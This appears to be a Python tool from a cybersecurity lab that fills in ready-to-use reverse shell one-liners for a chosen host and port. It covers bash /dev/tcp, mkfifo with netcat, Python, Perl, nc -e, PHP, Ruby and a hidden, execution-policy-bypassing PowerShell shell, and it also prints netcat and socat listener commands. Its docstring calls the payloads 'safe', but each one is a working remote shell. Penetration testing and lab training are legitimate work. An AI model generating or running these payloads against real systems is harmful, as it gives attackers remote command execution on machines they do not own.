#!/usr/bin/env python3
"""Callback listener — generates safe payloads for common reverse shell / callback listeners.

L4 Cyber Security Lab — Python Assisted Tools
"""

import json, sys
from datetime import datetime, timezone

def now_iso():
    return datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")

REV_SHELL_TEMPLATES = {
    "bash": {
        "desc": "Bash reverse shell",
        "template": "bash -i >& /dev/tcp/{host}/{port} 0>&1",
    },
    "bash_mkfifo": {
        "desc": "Bash mkfifo reverse shell (stable)",
        "template": "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {host} {port} >/tmp/f",
    },
    "python": {
        "desc": "Python reverse shell",
        "template": "python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"{host}\",{port}));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call([\"/bin/sh\",\"-i\"]);'",
    },
    "python_short": {
        "desc": "Python reverse shell (short form)",
        "template": "python3 -c 'import os,pty,socket;s=socket.socket();s.connect((\"{host}\",{port}));[os.dup2(s.fileno(),f)for f in(0,1,2)];pty.spawn(\"/bin/sh\")'",
    },
    "perl": {
        "desc": "Perl reverse shell",
        "template": "perl -e 'use Socket;$i=\"{host}\";$p={port};socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));if(connect(S,sockaddr_in($p,inet_aton($i)))){{open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");}};'",
    },
    "nc": {
        "desc": "Netcat reverse shell",
        "template": "nc -e /bin/sh {host} {port}",
    },
    "nc_macos": {
        "desc": "Netcat macOS (no -e) reverse shell",
        "template": "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {host} {port} >/tmp/f",
    },
    "php": {
        "desc": "PHP reverse shell",
        "template": "php -r '$sock=fsockopen(\"{host}\",{port});exec(\"/bin/sh -i <&3 >&3 2>&3\");'",
    },
    "ruby": {
        "desc": "Ruby reverse shell",
        "template": "ruby -rsocket -e 'c=TCPSocket.new(\"{host}\",{port});while(cmd=c.gets);IO.popen(cmd,\"r\"){{|io|c.print io.read}};end'",
    },
    "powershell": {
        "desc": "PowerShell reverse shell",
        "template": "powershell -NoP -NonI -W Hidden -Exec Bypass -Command \"$client = New-Object System.Net.Sockets.TCPClient('{host}',{port});$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{{0}};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){{;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()}};$client.Close()\"",
    },
    "nc_listener": {
        "desc": "Netcat listener command",
        "template": "nc -lvnp {port}",
    },
    "rlwrap_nc": {
        "desc": "rlwrap netcat listener (better TTY)",
        "template": "rlwrap nc -lvnp {port}",
    },
    "socat_listener": {
        "desc": "Socat listener",
        "template": "socat TCP-LISTEN:{port},reuseaddr,fork EXEC:/bin/sh",
    },
}

def list_shells() -> dict:
    return {k: {"desc": v["desc"]} for k, v in REV_SHELL_TEMPLATES.items()}

def generate_shell(shell_type: str, host: str, port: int) -> dict:
    if shell_type not in REV_SHELL_TEMPLATES:
        return {"error": f"Unknown shell type: {shell_type}. Available: {', '.join(REV_SHELL_TEMPLATES.keys())}"}
    template = REV_SHELL_TEMPLATES[shell_type]
    payload = template["template"].format(host=host, port=port)
    return {
        "type": shell_type,
        "desc": template["desc"],
        "host": host,
        "port": port,
        "payload": payload,
        "listener": REV_SHELL_TEMPLATES["nc_listener"]["template"].format(port=port),
    }

def main():
    if len(sys.argv) < 2:
        print(json.dumps({"ok": False, "error": "Usage: listener_assist.py <action> [args]"}, indent=2))
        sys.exit(1)
    action = sys.argv[1]
    try:
        extra = json.loads(sys.argv[2]) if len(sys.argv) > 2 else {}
    except (json.JSONDecodeError, IndexError):
        extra = {}

    if action == "list-shells":
        print(json.dumps({"ok": True, "action": "list-shells", "shells": list_shells(), "ts": now_iso()}, indent=2))

    elif action == "generate":
        stype = extra.get("shell_type", "bash")
        host = extra.get("host", "127.0.0.1")
        port = extra.get("port", 4444)
        r = generate_shell(stype, host, port)
        print(json.dumps({"ok": "error" not in r, "action": "generate", "result": r, "ts": now_iso()}, indent=2))

    elif action == "listener-command":
        port = extra.get("port", 4444)
        print(json.dumps({"ok": True, "action": "listener-command", "nc": f"nc -lvnp {port}", "rlwrap": f"rlwrap nc -lvnp {port}", "socat": f"socat TCP-LISTEN:{port},reuseaddr,fork EXEC:/bin/sh", "ts": now_iso()}, indent=2))

    else:
        print(json.dumps({"ok": False, "error": f"Unknown action: {action}"}, indent=2))

if __name__ == "__main__":
    main()